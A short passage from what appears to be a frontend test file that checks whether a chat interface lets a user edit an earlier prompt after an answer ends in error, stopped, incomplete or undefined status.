  it.each(['error', 'stopped', 'incomplete', undefined] as const)('allows editing after a %s answer', async status => {
    const container = await renderChat({ session: sessionFixture({ messages: [
      messages[0], { ...messages[1], status }
    ] }) });
    expect((await openEdit(container)).value).toBe('Earlier prompt');
  });
});
